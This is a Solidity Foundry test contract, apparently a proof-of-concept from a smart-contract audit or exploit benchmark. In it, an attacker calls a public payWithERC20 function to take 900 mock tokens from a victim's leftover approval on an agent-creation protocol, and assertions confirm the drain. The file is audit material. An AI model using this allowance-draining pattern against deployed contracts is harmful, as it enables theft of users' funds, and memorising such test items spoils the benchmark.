// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9119_L05_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);

        // Owner configures payment token and agent-creation cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim approves a large allowance for normal protocol use and creates an agent
        address victim = address(0xBEEF);
        _victim(victim);
        _protocol(address(blueprint));
        mockToken.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), 1000e18);
        blueprint.createAgentWithToken(
            bytes32(uint256(1)),
            "base64Proposal",
            address(0),
            "https://server",
            address(mockToken)
        );
        vm.stopPrank();

        // Attacker drains the victim's remaining allowance via the public payWithERC20
        address attacker = address(0xA77AC);
        _attacker(attacker);
        uint256 victimBefore = mockToken.balanceOf(victim);
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 900e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 900e18, "attacker drained victim");
        assertLt(mockToken.balanceOf(victim), victimBefore, "victim lost funds");
    }
}
